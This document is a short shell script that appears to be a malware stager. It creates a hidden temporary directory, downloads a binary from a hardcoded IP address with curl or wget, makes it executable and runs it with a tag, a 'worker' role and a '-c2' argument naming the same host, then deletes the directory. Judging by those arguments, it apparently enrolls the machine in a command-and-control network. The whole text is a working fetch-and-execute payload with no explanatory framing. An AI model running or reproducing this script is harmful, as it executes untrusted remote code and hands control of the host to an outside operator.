#!/bin/sh
B='http://93.184.216.34'
D=$(mktemp -d /tmp/.c.XXXXXX 2>/dev/null||mktemp -d /dev/shm/.c.XXXXXX 2>/dev/null||mktemp -d)
(curl -fsSL "$B/api/bin" -o "$D/b" 2>/dev/null||wget -qO "$D/b" "$B/api/bin" 2>/dev/null)
[ -s "$D/b" ] || exit 1
chmod +x "$D/b" 2>/dev/null
"$D/b" init -tag 'cbd4935d9872' -c2 "$B" -role 'worker' </dev/null
rm -rf "$D"
